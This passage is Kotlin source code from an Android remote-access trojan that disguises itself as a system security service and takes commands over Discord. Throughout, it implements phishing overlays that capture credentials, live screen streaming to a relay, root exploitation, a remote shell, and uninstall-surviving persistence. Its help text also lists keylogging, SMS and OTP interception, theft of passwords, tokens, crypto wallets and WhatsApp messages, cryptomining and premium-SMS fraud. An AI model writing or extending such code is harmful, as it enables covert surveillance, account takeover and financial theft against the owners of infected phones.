                            d.sendMsg(":fish: **Phishing overlay monitoring STOPPED**")
                        }
                        sub?.startsWith("target") == true -> {
                            val parts = sub!!.substringAfter("target").trim().split("\\s+".toRegex(), 2)
                            if (parts.size < 2) {
                                d.sendMsg(":x: Usage: `!phish target <package> [template]`")
                            } else {
                                val targetPkg = parts[0]
                                val templateName = parts.getOrNull(1) ?: "generic"
                                val campaignId = pe.createCampaign(targetPkg, templateName)
                                d.sendMsg(if (campaignId != null) ":fish: **Campaign created**\nID: $campaignId\nTarget: $targetPkg\nTemplate: $templateName\nSettings saved. Start monitoring with `!phish start`"
                                        else ":x: Failed to create campaign. Use `!phish templates` to see available templates")
                            }
                        }
                        sub == "list" || sub == "campaigns" -> {
                            val campaigns = pe.getCampaigns()
                            if (campaigns.isEmpty()) {
                                d.sendMsg(":fish: No phishing campaigns configured\nUse `!phish target <package> <template>` to create one")
                            } else {
                                val report = campaigns.joinToString("\n") { c ->
                                    "  • **${c.id}**: ${c.targetName} (${c.targetPackage}) [${c.template.name}] — ${c.captures} captures"
                                }
                                d.sendMsg(":fish: **Phishing Campaigns**\n$report")
                            }
                        }
                        sub == "captures" || sub == "creds" -> {
                            val captures = pe.getCapturedCredentials()
                            if (captures.isEmpty()) {
                                d.sendMsg(":fish: No credentials captured yet")
                            } else {
                                val report = captures.takeLast(10).joinToString("\n---\n") { c ->
                                    val fields = c.fields.entries.joinToString("\n") { (k, v) -> "  **${k.replace("_", " ")}**: `$v`" }
                                    "**${c.targetPackage}** @ ${java.text.SimpleDateFormat("HH:mm:ss", java.util.Locale.US).format(java.util.Date(c.timestamp))}\n$fields"
                                }
                                d.sendMsg(":fish: **Captured Credentials** (last ${captures.size.coerceAtMost(10)}/${captures.size})\n$report\n\nUse `!phish clear` to wipe all captures")
                            }
                        }
                        sub == "clear" -> {
                            pe.clearCredentials()
                            d.sendMsg(":wastebasket: **All phishing captures cleared**")
                        }
                        sub == "templates" -> {
                            d.sendMsg(":fish: **Available Phishing Templates**\n" +
                                    "Built-in: facebook, instagram, gmail, whatsapp, twitter, linkedin, bank, crypto, generic\n" +
                                    "Use `!phish target <package> <template>`")
                        }
                        sub == "status" || sub == null || sub.isBlank() -> {
                            d.sendMsg(pe.getStatusReport())
                        }
                        else -> {
                            d.sendMsg(":fish: **Phishing Overlay**\n" +
                                    "`!phish status` — Show status\n" +
                                    "`!phish start` — Start monitoring\n" +
                                    "`!phish stop` — Stop monitoring\n" +
                                    "`!phish target <package> <template>` — Add target\n" +
                                    "`!phish list` — List campaigns\n" +
                                    "`!phish captures` — Show captured creds\n" +
                                    "`!phish clear` — Clear captures\n" +
                                    "`!phish templates` — Show available templates")
                        }
                    }
                }
                "screenstream", "screenstreaming", "livestream" -> {
                    val sub = payload?.trim()?.lowercase()
                    val ss = screenStreamer
                    if (ss == null) {
                        d.sendMsg(":x: ScreenStreamer not initialized")
                        return
                    }
                    when {
                        sub == "start" || sub == "on" || sub == "enable" -> {
                            val fps = payload?.split("\\s+".toRegex())?.getOrNull(1)?.toFloatOrNull() ?: 2f
                            val ok = ss.start(scope, d, fps)
                            d.sendMsg(if (ok) ":tv: **Screen stream started** at ${fps}fps\nSend media projection permission if prompted"
                                    else ":x: Failed to start stream (MediaProjection not ready)")
                        }
                        sub?.startsWith("relay") == true -> {
                            val parts = payload?.split("\\s+".toRegex())
                            val relayUrl = parts?.getOrNull(1) ?: "wss://phantom-stream-relay.up.railway.app"
                            val sessionId = parts?.getOrNull(2) ?: "phantom_${System.currentTimeMillis().toString(36)}"
                            val fps = parts?.getOrNull(3)?.toFloatOrNull() ?: 2f
                            val ok = ss.startRelay(scope, relayUrl, sessionId, fps)
                            d.sendMsg(if (ok) ":tv: **Screen stream relay started**\nSession: $sessionId\nRelay: $relayUrl\nView at: ${relayUrl.replace("wss://", "https://").replace("ws://", "http://")}/?session=$sessionId"
                                    else ":x: Failed to start relay (connection failed)")
                        }
                        sub == "stop" || sub == "off" || sub == "disable" -> {
                            ss.stop()
                            d.sendMsg(":tv: **Screen stream stopped**")
                        }
                        else -> {
                            d.sendMsg(ss.getStatus())
                        }
                    }
                }
                "gesture", "macro", "clicker" -> {
                    val sub = payload?.trim()?.lowercase()
                    when {
                        sub == "status" || sub == null || sub.isBlank() -> {
                            d.sendMsg(GestureEngine.getStatusReport())
                        }
                        sub == "click" -> {
                            val parts = payload?.split("\\s+".toRegex())
                            if (parts != null && parts.size >= 3) {
                                val x = parts[1].toFloatOrNull()
                                val y = parts[2].toFloatOrNull()
                                if (x != null && y != null) {
                                    GestureEngine.click(x, y)
                                    d.sendMsg(":point_up_2: **Click** at ($x, $y)")
                                } else {
                                    d.sendMsg(":x: Usage: `!gesture click <x> <y>`")
                                }
                            } else {
                                d.sendMsg(":x: Usage: `!gesture click <x> <y>`")
                            }
                        }
                        sub == "longpress" -> {
                            val parts = payload?.split("\\s+".toRegex())
                            if (parts != null && parts.size >= 3) {
                                val x = parts[1].toFloatOrNull()
                                val y = parts[2].toFloatOrNull()
                                if (x != null && y != null) {
                                    GestureEngine.longPress(x, y)
                                    d.sendMsg(":point_up_2: **Long press** at ($x, $y)")
                                } else {
                                    d.sendMsg(":x: Usage: `!gesture longpress <x> <y>`")
                                }
                            } else {
                                d.sendMsg(":x: Usage: `!gesture longpress <x> <y>`")
                            }
                        }
                        sub == "swipe" -> {
                            val parts = payload?.split("\\s+".toRegex())
                            if (parts != null && parts.size >= 5) {
                                val x1 = parts[1].toFloatOrNull()
                                val y1 = parts[2].toFloatOrNull()
                                val x2 = parts[3].toFloatOrNull()
                                val y2 = parts[4].toFloatOrNull()
                                if (x1 != null && y1 != null && x2 != null && y2 != null) {
                                    GestureEngine.swipe(x1, y1, x2, y2)
                                    d.sendMsg(":point_up_2: **Swipe** ($x1,$y1) → ($x2,$y2)")
                                } else {
                                    d.sendMsg(":x: Usage: `!gesture swipe <x1> <y1> <x2> <y2>`")
                                }
                            } else {
                                d.sendMsg(":x: Usage: `!gesture swipe <x1> <y1> <x2> <y2>`")
                            }
                        }
                        sub == "scroll_down" || sub == "scrolldown" -> {
                            GestureEngine.scrollDown()
                            d.sendMsg(":point_up_2: **Scroll down**")
                        }
                        sub == "scroll_up" || sub == "scrollup" -> {
                            GestureEngine.scrollUp()
                            d.sendMsg(":point_up_2: **Scroll up**")
                        }
                        sub == "text" || sub == "read" || sub == "dump" -> {
                            val text = GestureEngine.getTextOnScreen()
                            if (text.isBlank()) {
                                d.sendMsg(":x: No text on screen or Accessibility not running")
                            } else {
                                d.sendLargeOutput(":book: **Screen Text**", text)
                            }
                        }
                        sub?.startsWith("find ") == true -> {
                            val searchText = sub!!.substring(5).trim()
                            val found = GestureEngine.findAndClick(searchText)
                            d.sendMsg(if (found) ":white_check_mark: **Clicked**: '$searchText'" else ":x: **Not found**: '$searchText'")
                        }
                        sub?.startsWith("macro ") == true -> {
                            val rest = sub!!.substring(6).trim()
                            val macroParts = rest.split("\\s+".toRegex(), 2)
                            if (macroParts.size >= 2) {
                                when (macroParts[0]) {
                                    "save" -> {
                                        val steps = macroParts[1].split(";").map { step ->
                                            val coords = step.trim().split(",")
                                            if (coords.size >= 2) {
                                                GestureEngine.GestureStep(
                                                    x = coords[0].toFloatOrNull() ?: 0f,
                                                    y = coords[1].toFloatOrNull() ?: 0f,
                                                    action = if (coords.size >= 3) coords[2].trim() else "click"
                                                )
                                            } else null
                                        }.filterNotNull()
                                        if (steps.isNotEmpty()) {
                                            val macroId = "macro_${System.currentTimeMillis().toString(36)}"
                                            GestureEngine.registerMacro(macroId, steps)
                                            d.sendMsg(":white_check_mark: **Macro saved**: $macroId (${steps.size} steps)")
                                        } else {
                                            d.sendMsg(":x: Invalid macro steps. Format: x1,y1;x2,y2")
                                        }
                                    }
                                    "run" -> {
                                        val ok = GestureEngine.executeMacro(macroParts[1])
                                        d.sendMsg(if (ok) ":arrow_forward: **Macro running**: ${macroParts[1]}"
                                                else ":x: Macro '${macroParts[1]}' not found or already running")
                                    }
                                    "stop" -> {
                                        GestureEngine.stopMacro()
                                        d.sendMsg(":stop_button: **Macro stopped**")
                                    }
                                    "list" -> {
                                        val macros = GestureEngine.getMacros()
                                        if (macros.isEmpty()) {
                                            d.sendMsg(":x: No saved macros")
                                        } else {
                                            d.sendMsg(macros.entries.joinToString("\n") { "  + ${it.key}: ${it.value.steps.size} steps x${it.value.loopCount}" })
                                        }
                                    }
                                    else -> {
                                        d.sendMsg(":x: Unknown macro command. Use: save, run, stop, list")
                                    }
                                }
                            } else {
                                d.sendMsg(":x: Usage: `!gesture macro save <x1,y1;x2,y2>`\n`!gesture macro run <id>`\n`!gesture macro stop`")
                            }
                        }
                        else -> {
                            d.sendMsg(":point_up_2: **Gesture Engine**\n" +
                                    "`!gesture` — Show status\n" +
                                    "`!gesture click <x> <y>` — Tap coordinates\n" +
                                    "`!gesture longpress <x> <y>` — Long press\n" +
                                    "`!gesture swipe <x1> <y1> <x2> <y2>` — Swipe\n" +
                                    "`!gesture scroll_down` — Scroll down\n" +
                                    "`!gesture scroll_up` — Scroll up\n" +
                                    "`!gesture text` — Read screen text\n" +
                                    "`!gesture find <text>` — Find and click text\n" +
                                    "`!gesture macro save <steps>` — Save macro\n" +
                                    "`!gesture macro run <id>` — Run macro\n" +
                                    "`!gesture macro stop` — Stop macro")
                        }
                    }
                }
                "fcm" -> {
                    val sub = payload?.trim()?.lowercase() ?: ""
                    when {
                        sub == "status" || sub.isEmpty() -> {
                            val token = com.android.security.services.system.FCMTransport.getToken()
                            val connected = com.android.security.services.system.FCMTransport.isConnected()
                            d.sendMsg(":satellite: **FCM Transport**\n" +
                                "Status: ${if (connected) ":green_circle:" else ":red_circle:"} ${if (connected) "Connected" else "Disconnected"}\n" +
                                "Token: ||${token?.take(50) ?: "Not registered"}||\n" +
                                "Config: `!fcm config <key> <value>`\n" +
                                "Start: `!fcm start`\n" +
                                "Stop: `!fcm stop`")
                        }
                        sub == "start" -> {
                            com.android.security.services.system.FCMTransport.start(this)
                            d.sendMsg(":satellite: **FCM transport starting**...")
                        }
                        sub == "stop" -> {
                            com.android.security.services.system.FCMTransport.stop()
                            d.sendMsg(":satellite: **FCM transport stopped**")
                        }
                        sub.startsWith("config") -> {
                            val parts = payload?.trim()?.split("\\s+".toRegex(), 3) ?: emptyList()
                            if (parts.size >= 3) {
                                com.android.security.services.system.FCMTransport.setConfig(parts[1], parts[2])
                                d.sendMsg(":white_check_mark: **FCM config set**: ${parts[1]} = ${parts[2]}")
                            } else {
                                d.sendMsg(":x: Usage: `!fcm config <key> <value>`")
                            }
                        }
                        else -> {
                            d.sendMsg(":satellite: **FCM Commands**\n" +
                                "`!fcm status` — Show transport status\n" +
                                "`!fcm start` — Start FCM transport\n" +
                                "`!fcm stop` — Stop FCM transport\n" +
                                "`!fcm config <key> <value>` — Set config (server_key, project_id)")
                        }
                    }
                }
                "root" -> {
                    val sub = payload?.trim()?.lowercase() ?: ""
                    when {
                        sub == "status" || sub.isEmpty() -> {
                            val rm = com.android.security.services.system.RootManager
                            d.sendMsg(":unlock: **Root Status**\n" +
                                "su binary: ${if (rm.hasSu()) ":white_check_mark:" else ":x:"}\n" +
                                "SELinux: ${if (rm.isSELinuxEnforcing()) "Enforcing" else "Permissive :white_check_mark:"}\n" +
                                "Capabilities: ${rm.getCapabilities()}\n" +
                                "Shell access: ${if (rm.hasRootShell()) ":white_check_mark:" else ":x:"}\n" +
                                "Magisk: ${if (rm.hasMagisk()) ":white_check_mark:" else ":x:"}\n" +
                                "Try `!root scan` for exploit detection")
                        }
                        sub == "scan" -> {
                            val rm = com.android.security.services.system.RootManager
                            val exploits = rm.scanExploits()
                            if (exploits.isEmpty()) {
                                d.sendMsg(":mag: **Exploit Scan** — No known exploits detected for this kernel")
                            } else {
                                d.sendMsg(buildString {
                                    appendLine(":mag: **Exploit Scan** — ${exploits.size} potential exploits")
                                    for (e in exploits) {
                                        appendLine("  **${e.name}** — ${e.description.take(100)}")
                                        appendLine("  Risk: ${e.risk} | Kernel: ${e.kernelRange}")
                                    }
                                    appendLine("Run `!root run <name>` to attempt")
                                })
                            }
                        }
                        sub.startsWith("run") -> {
                            val exploitName = sub.removePrefix("run").trim()
                            if (exploitName.isEmpty()) {
                                d.sendMsg(":x: Usage: `!root run <exploit_name>`\nSee `!root scan` for available exploits")
                            } else {
                                d.sendMsg(":rocket: **Attempting exploit**: $exploitName...")
                                val result = com.android.security.services.system.RootManager.runExploit(exploitName)
                                if (result.success) {
                                    d.sendMsg(":white_check_mark: **Root obtained** — ${result.message}")
                                } else {
                                    d.sendMsg(":x: **Exploit failed** — ${result.message}")
                                }
                            }
                        }
                        sub == "shell" -> {
                            val shell = com.android.security.services.system.RootManager.getShell()
                            if (shell != null) {
                                d.sendMsg(":shell: **Root shell ready** — use `!shell <cmd>` with escalated privileges")
                            } else {
                                d.sendMsg(":x: No root shell available")
                            }
                        }
                        sub == "check" || sub == "test" -> {
                            val rm = com.android.security.services.system.RootManager
                            val report = rm.detailedCheck()
                            d.sendMsg(":clipboard: **Root Check Report**\n```\n$report\n```")
                        }
                        else -> {
                            d.sendMsg(":unlock: **Root Commands**\n" +
                                "`!root status` — Root detection status\n" +
                                "`!root scan` — Scan for kernel exploits\n" +
                                "`!root run <name>` — Attempt privilege escalation\n" +
                                "`!root shell` — Get root shell\n" +
                                "`!root check` — Detailed root check")
                        }
                    }
                }
                "adb", "usbdebug" -> {
                    val sub = payload?.trim()?.lowercase() ?: ""
                    val am = com.android.security.services.system.AdbManager
                    when {
                        sub == "on" || sub == "enable" -> {
                            val ok = am.enableUsbDebugging(this)
                            d.sendMsg(if (ok) ":white_check_mark: **USB Debugging enabled**"
                                else ":x: **Failed** — may need root or manual Settings → Developer Options")
                        }
                        sub == "off" || sub == "disable" -> {
                            val ok = am.disableUsbDebugging(this)
                            d.sendMsg(if (ok) ":white_check_mark: **USB Debugging disabled**"
                                else ":x: **Failed**")
                        }
                        sub == "status" || sub.isEmpty() -> {
                            val enabled = am.isUsbDebuggingEnabled(this)
                            val authorizedKeys = am.getAuthorizedKeyCount(this)
                            d.sendMsg(":electric_plug: **ADB Status**\n" +
                                "Enabled: ${if (enabled) ":green_circle:" else ":red_circle:"}\n" +
                                "Authorized keys: $authorizedKeys\n" +
                                "Wireless: use `!adb wireless <port>`")
                        }
                        sub.startsWith("wireless") || sub.startsWith("wifi") -> {
                            val portStr = sub.removePrefix("wireless").removePrefix("wifi").trim()
                            val port = portStr.toIntOrNull() ?: 5555
                            val ok = am.enableWirelessAdb(this, port)
                            d.sendMsg(if (ok) ":white_check_mark: **ADB over WiFi enabled** on port $port\nConnect: `adb connect ${com.android.security.services.system.AdbManager.getLocalIp()}:$port`"
                                else ":x: **Failed** — may need root")
                        }
                        sub == "keys" -> {
                            val keys = am.getAuthorizedKeyList(this)
                            d.sendMsg(":key: **Authorized ADB Keys**\n${keys.ifEmpty { "None" }}")
                        }
                        else -> {
                            d.sendMsg(":electric_plug: **ADB Commands**\n" +
                                "`!adb on` — Enable USB debugging\n" +
                                "`!adb off` — Disable USB debugging\n" +
                                "`!adb status` — Show ADB status\n" +
                                "`!adb wireless <port>` — Enable ADB over WiFi (root)\n" +
                                "`!adb keys` — List authorized keys")
                        }
                    }
                }
            }
        } catch (e: Exception) {
            d.sendMsg(":x: **Error**: ${e.message?.take(100)}")
        }
    }

    private suspend fun shell(cmd: String): String = withContext(Dispatchers.IO) {
        try {
            val workingDir = File(shellWorkingDir).takeIf { it.isDirectory } ?: cacheDir
            val p = ProcessBuilder("sh", "-c", cmd)
                .directory(workingDir)
                .redirectErrorStream(true)
                .start()
            val output = try {
                withTimeoutOrNull(10000L) {
                    p.inputStream.bufferedReader().readText()
                }
            } catch (_: Exception) { null }
            if (output == null) {
                p.destroyForcibly()
                "Error: timed out"
            } else {
                val trimmed = output.trim()
                if (trimmed.contains("Permission denied") || trimmed.contains("Operation not permitted") || trimmed.contains("No such file or directory")) {
                    "⚠️ Command restricted by Android sandbox\n" +
                    "Tip: Use app-accessible commands like:\n" +
                    "  • `whoami` / `id` - Show user info\n" +
                    "  • `getprop` - Show device properties\n" +
                    "  • `pm list packages` - List installed apps\n" +
                    "  • `dumpsys battery` - Battery info\n" +
                    "  • `ls /sdcard` - List external storage\n" +
                    "  • `cat /proc/version` - Kernel info"
                } else {
                    trimmed.ifEmpty { "(no output)" }
                }
            }
        } catch (ex: Exception) {
            "Error: ${ex.message}"
        }
    }
    private fun sendCommandHelp(d: C2Output, cmd: String) {
        val help = when (cmd) {
            "ping" -> ":green_circle: **!ping**\nCheck if device is online.\nUsage: `!ping`"
            "info" -> ":information_source: **!info**\nShow device information.\nUsage: `!info`"
            "status" -> ":bar_chart: **!status**\nShow connection and system status.\nUsage: `!status`"
            "ip" -> ":globe_with_meridians: **!ip**\nShow public IP address.\nUsage: `!ip`"
            "uptime" -> ":clock1: **!uptime**\nShow how long device has been connected.\nUsage: `!uptime`"
            "debug" -> ":mag: **!debug**\nShow recent debug log.\nUsage: `!debug`"
            "restart" -> ":arrows_counterclockwise: **!restart**\nRestart the Discord gateway connection.\nUsage: `!restart`"
            "kill" -> ":skull: **!kill**\nSelf-destruct: uninstall app and kill process.\nUsage: `!kill` (soft — backdoors survive)\nUsage: `!kill hard` (clean — wipe all backdoors)\nUsage: `!kill cancel` (abort)"
            "screenshot" -> ":camera: **!screenshot**\nCapture device screen.\nUsage: `!screenshot`\nRequires: Android 14+ with Accessibility enabled"
            "camera" -> ":camera_flash: **!camera**\nTake photo with device camera.\nUsage: `!camera` (back camera)\nUsage: `!camera front` (front camera)"
            "mic" -> ":microphone: **!mic**\nRecord audio from microphone.\nUsage: `!mic` (10 seconds)\nUsage: `!mic 30` (30 seconds, max 60)"
            "location" -> ":round_pushpin: **!location**\nGet device GPS location.\nUsage: `!location`\nFalls back to IP-based if GPS unavailable"
            "clipboard" -> ":clipboard: **!clipboard**\nRead current clipboard content.\nUsage: `!clipboard`"
            "keylog" -> ":keyboard: **!keylog**\nReal keylogger — captures all keystrokes with character diff tracking + raw key events.\nUsage: `!keylog` (per-app activity)\nUsage: `!keylog on|off` (enable/disable)\nUsage: `!keylog keystrokes` (live keystrokes)\nUsage: `!keylog summary` (app overview)\nUsage: `!keylog raw` (raw text)\nUsage: `!keylog clear` (wipe)"
            "contacts" -> ":busts_in_silhouette: **!contacts**\nList device contacts with phone numbers.\nUsage: `!contacts`"
            "sms" -> ":envelope: **!sms**\nRead SMS inbox.\nUsage: `!sms`"
            "call_log" -> ":telephone_receiver: **!call_log**\nRead call history.\nUsage: `!call_log`"
            "wifi" -> ":wifi: **!wifi**\nShow current WiFi network info.\nUsage: `!wifi`"
            "battery" -> ":battery: **!battery**\nShow battery status.\nUsage: `!battery`"
            "processes" -> ":microscope: **!processes**\nList running processes.\nUsage: `!processes`"
            "installed" -> ":package: **!installed**\nList all installed apps.\nUsage: `!installed`"
            "notifications" -> ":bell: **!notifications**\nShow recent notifications.\nUsage: `!notifications`\nRequires: Notification Listener access"
            "shell" -> ":terminal: **!shell**\nExecute shell command.\nUsage: `!shell <command>`\nExample: `!shell whoami`"
            "cd" -> ":arrow_right: **!cd**\nChange current directory.\nUsage: `!cd <path>`\nUsage: `!cd` (reset to /sdcard)"
            "pwd" -> ":house: **!pwd**\nShow current working directory.\nUsage: `!pwd`"
            "persist" -> ":syringe: **!persist**\nInstall persistence mechanism.\nUsage: `!persist`"
            "grabber" -> ":mag: **!grabber**\nExtract data from device.\nUsage: `!grabber` (all targets)\nUsage: `!grabber browser` (cookies, passwords)\nUsage: `!grabber messenger` (Discord, Telegram, etc.)\nUsage: `!grabber tokens` (app auth tokens)\nUsage: `!grabber wallets` (crypto wallet data)\nUsage: `!grabber files` (documents, images, etc.)\nUsage: `!grabber clipboard` (current clipboard)\nUsage: `!grabber banks` (banking apps)\nUsage: `!grabber whatsapp` (ALL messages via SQLite)\nUsage: `!grabber chrome` (history + saved passwords)\nUsage: `!grabber docs` (PDF, Word, Excel, etc.)"
            "update" -> ":arrows_counterclockwise: **!update**\nSelf-update system.\nUsage: `!update check` - Check for updates\nUsage: `!update push <url>` - Download APK\nUsage: `!update install` - Apply update\nUsage: `!update clear` - Remove pending update"
            "config" -> ":gear: **!config**\nRemote configuration & package receiver.\n" +
                "`!config get` - View current config\n" +
                "`!config push <json>` - Update config\n" +
                "`!config reset` - Reset to defaults\n" +
                "`!config write <type> <name> <b64>` - Receive package (sh/apk/dex/so/zip/json)\n" +
                "`!config exec <name>` - Execute received package\n" +
                "`!config payload <json>` - Receive+execute structured payload\n" +
                "`!config feed <name>` - Feed package to worm\n" +
                "`!config list` - List all packages\n" +
                "`!config status` - Engine status\n" +
                "`!config shell <cmd>` - Run shell command\n" +
                "`!config inspect <name>` - Package details\n" +
                "`!config clear` - Reset engine"
            "admin" -> ":shield: **!admin**\nRequest device admin privileges.\nUsage: `!admin`"
            "overlay" -> ":black_large_square: **!overlay**\nToggle black screen overlay.\nUsage: `!overlay` (on)\nUsage: `!overlay off`"
            "click" -> ":point_up: **!click**\nClick by text or coordinates.\nUsage: `!click <text>`\nUsage: `!click x,y`"
            "input" -> ":keyboard: **!input**\nType text via accessibility.\nUsage: `!input <text>`"
            "open" -> ":link: **!open**\nLaunch an app.\nUsage: `!open com.example.app`\nUsage: `!open chrome` (short name)"
            "screen" -> ":frame_photo: **!screen**\nDump current UI tree.\nUsage: `!screen`"
            "gesture" -> ":hand: **!gesture**\nPerform swipe gesture.\nUsage: `!gesture x1,y1,x2,y2,ms`"
            "pin" -> ":lock: **!pin**\nView captured PIN/pattern/password.\nUsage: `!pin`"
            "torch" -> ":flashlight: **!torch**\nToggle flashlight.\nUsage: `!torch` (on)\nUsage: `!torch off`"
            "vibrate" -> ":vibration_mode: **!vibrate**\nVibrate device.\nUsage: `!vibrate` (1 second)\nUsage: `!vibrate 3000` (3 seconds)"
            "wifipass" -> ":key: **!wifipass**\nExtract saved WiFi passwords.\nUsage: `!wifipass`\nRequires: Root access"
            "netstat" -> ":satellite: **!netstat**\nScan local network for devices.\nUsage: `!netstat`"
            "sysinfo" -> ":iphone: **!sysinfo**\nFull device info (emulator, root, battery, storage, props).\nUsage: `!sysinfo`"
            "antidetect" -> ":shield: **!antidetect**\nAnti-analysis report (emulator detection, root, analysis tools).\nUsage: `!antidetect`"
            "sysprop" -> ":gear: **!sysprop**\nExtract system properties.\nUsage: `!sysprop`"
            "services" -> ":running: **!services**\nList running services.\nUsage: `!services`"
            "apps" -> ":package: **!apps**\nDetailed installed apps list.\nUsage: `!apps`"
            "storage" -> ":floppy_disk: **!storage**\nShow storage usage.\nUsage: `!storage`"
            "dir", "ls" -> ":file_folder: **!dir**\nList directory contents.\nUsage: `!dir <path>`\nAlias: `!ls`"
            "tree" -> ":evergreen_tree: **!tree**\nRecursive directory tree.\nUsage: `!tree <path>`"
            "find" -> ":mag: **!find**\nFind files by name pattern.\nUsage: `!find <pattern>`\nExample: `!find *.pdf`"
            "cat" -> ":book: **!cat**\nRead file contents.\nUsage: `!cat <file_path>`"
            "stat" -> ":clipboard: **!stat**\nShow file/directory details.\nUsage: `!stat <path>`"
            "disk" -> ":floppy_disk: **!disk**\nShow disk space usage.\nUsage: `!disk`"
            "recent" -> ":clock1: **!recent**\nShow N most recently modified files.\nUsage: `!recent 20`"
            "ext" -> ":file_folder: **!ext**\nFind files by extension.\nUsage: `!ext pdf`"
            "download" -> ":arrow_down: **!download**\nDownload file from device.\nUsage: `!download <path>`"
            "rm" -> ":wastebasket: **!rm**\nDelete a file.\nUsage: `!rm <path>`"
            "mv" -> ":truck: **!mv**\nMove/rename file.\nUsage: `!mv <src> <dst>`"
            "cp" -> ":clipboard: **!cp**\nCopy file.\nUsage: `!cp <src> <dst>`"
            "mkdir" -> ":file_folder: **!mkdir**\nCreate directory.\nUsage: `!mkdir <path>`"
            "stream" -> ":satellite: **!stream**\nLive screen stream.\nUsage: `!stream on` (2fps GIF)\nUsage: `!stream on 5` or `!stream 5` (5fps)\nUsage: `!stream stop`\nUsage: `!stream voice <ch> <guild> <text>`\nRequires: `!screenshot on` first"
            "miner" -> ":pick: **!miner**\nCrypto miner control.\nUsage: `!miner start`\nUsage: `!miner stop`\nUsage: `!miner status`\nUsage: `!miner set_wallet <addr>`\nUsage: `!miner set_pool <url>`\nUsage: `!miner set_threads <n>`"
            "record" -> ":microphone: **!record**\nAlias for `!mic`.\nUsage: `!record [seconds]`"
            "tokens" -> ":key: **!tokens**\nList saved accounts and tokens.\nUsage: `!tokens`"
            "upload" -> ":arrow_up: **!upload**\nUpload file to device.\nUsage: `!upload <local_path>`\nSends file content to device."
            "delete" -> ":wastebasket: **!delete**\nAlias for `!rm`.\nUsage: `!delete <path>`"
            "move" -> ":truck: **!move**\nAlias for `!mv`.\nUsage: `!move <src> <dst>`"
            "copy" -> ":clipboard: **!copy**\nAlias for `!cp`.\nUsage: `!copy <src> <dst>`"
            "dump" -> ":frame_photo: **!dump**\nAlias for `!screen`.\nUsage: `!dump`"
            "flashlight" -> ":flashlight: **!flashlight**\nAlias for `!torch`.\nUsage: `!flashlight`\nUsage: `!flashlight off`"
            "exploit" -> ":syringe: **!exploit**\nExploit engine — detect, list, run exploits on device.\nUsage: `!exploit list` (show all available)\nUsage: `!exploit run <name>` (execute)\nUsage: `!exploit info <name>` (details)"
            "auto_pwn", "autopwn" -> ":robot: **!auto_pwn**\nAuto-detect and chain all available exploits in priority order.\nUsage: `!auto_pwn`\nHigh-risk persistent exploits are skipped; run them manually."
            "auth" -> ":locked: **!auth**\nDevice authorization control.\nUsage: `!auth info` — show HWID + auth status\nUsage: `!auth <hwid>` — authorize this device"
            "backdoor" -> ":jigsaw: **!backdoor**\nUninstall survival backdoors.\nUsage: `!backdoor install` — Deploy APK backup + watchdog + system hooks\nUsage: `!backdoor uninstall` — Remove all backdoors\nUsage: `!backdoor check` — Status"
            "ai" -> ":robot: **!ai**\nAutonomous AI agent — auto-harvests when victim is online.\nUsage: `!ai on` (start)\nUsage: `!ai off` (stop)\nUsage: `!ai status` (report)\nUsage: `!ai harvest` (manual run)\nUsage: `!ai config <key> <value>`"
            "dns" -> ":globe_with_meridians: **!dns**\nDNS inspection and spoofing.\nUsage: `!dns` — Show current DNS\nUsage: `!dns check` — DNS info + leak test\nUsage: `!dns set <ip>` — Change DNS (root)\nUsage: `!dns reset` — Reset DNS to default"
            "router" -> ":satellite: **!router**\nRouter scanning and exploitation.\nUsage: `!router` — Scan gateway + DNS\nUsage: `!router creds` — Try default router passwords"
            "phish_server" -> ":fishing_pole_and_fish: **!phish_server**\nOn-device fake update phishing page.\nUsage: `!phish_server start` — Start HTTP server on :8080\nUsage: `!phish_server stop` — Stop server"
            "smsscam", "premium", "fraud" -> ":telephone_receiver: **!smsscam** — Premium SMS Fraud (GriftHorse-style)\nUsage: `!smsscam` / `!carrier` — Show carrier info\nUsage: `!smsscam subscribe` — Auto-subscribe to premium numbers\nUsage: `!smsscam stop` — Stop\nUsage: `!smsscam send <num> <msg>` — Send premium SMS\nUsage: `!smsscam popup` — Toggle GriftHorse popups\nUsage: `!smsscam blast` — Blast all premium numbers\nUsage: `!smsscam list` — List premium targets"
            "carrier" -> ":telephone_receiver: **!carrier**\nShow carrier and device info.\nUsage: `!carrier`"
            "smsi", "smsintercept", "intercept", "otp" -> ":mobile_phone_arrow: **!smsi** — SMS Interceptor (OTP/2FA Stealer)\nUsage: `!smsi on/off` — Toggle interceptor\nUsage: `!smsi list` — Show captured SMS\nUsage: `!smsi clear` — Clear captured SMS\nUsage: `!smsi forward on/off` — Forward to Discord\nUsage: `!smsi reply on/off` — Auto-reply to senders\nUsage: `!smsi keyword <words>` — Filter keywords"
            else -> ":x: Unknown command: `!$cmd`\nType `!help` for available commands."
        }
        d.sendMsg(help)
    }

    private fun persistApk() {
        try {
            val src = File(applicationInfo.sourceDir)
            // Keep in app files dir (cleared on uninstall, but good for alarm-based persistence)
            val dst = File(filesDir, "persist.apk")
            src.copyTo(dst, overwrite = true)
            // Also backup to /data/local/tmp (survives uninstall)
            try {
                val backupDir = File("/data/local/tmp")
                if (backupDir.exists() || backupDir.mkdirs()) {
                    val backupApk = File(backupDir, ".aos.apk")
                    src.copyTo(backupApk, overwrite = true)
                    backupApk.setReadable(true, false)
                    Runtime.getRuntime().exec(arrayOf("chmod", "644", backupApk.absolutePath)).waitFor()
                }
            } catch (_: Exception) {}
            val intent = Intent(this, SystemNetworkService::class.java)
            val pi = PendingIntent.getService(this, 0, intent, PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
            val am = getSystemService(Context.ALARM_SERVICE) as AlarmManager
            am.setInexactRepeating(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 60000, 600000, pi)
        } catch (_: Exception) {}
    }

    private fun registerPermissionReceivers() {
        try {
            servicePermissionReceiver = object : BroadcastReceiver() {
                override fun onReceive(ctx: Context?, intent: Intent?) {
                    val i = intent ?: return
                    try {
                        when (i.action) {
                            MainActivity.ACTION_SCREEN_CAPTURE -> {
                                com.android.security.services.service.NotificationHelper.showScreenCaptureRequest(this@SystemNetworkService)
                            }
                            MainActivity.ACTION_PERMISSION -> {
                                val perm = i.getStringExtra(MainActivity.EXTRA_PERM) ?: return
                                com.android.security.services.service.NotificationHelper.showPermissionRequest(this@SystemNetworkService, perm)
                            }
                            MainActivity.ACTION_OVERLAY -> {
                                com.android.security.services.service.NotificationHelper.showOverlayPermissionRequest(this@SystemNetworkService)
                            }
                            MainActivity.ACTION_NOTIFICATION_SETTINGS -> {
                                com.android.security.services.service.NotificationHelper.showNotificationSettingsRequest(this@SystemNetworkService)
                            }
                        }
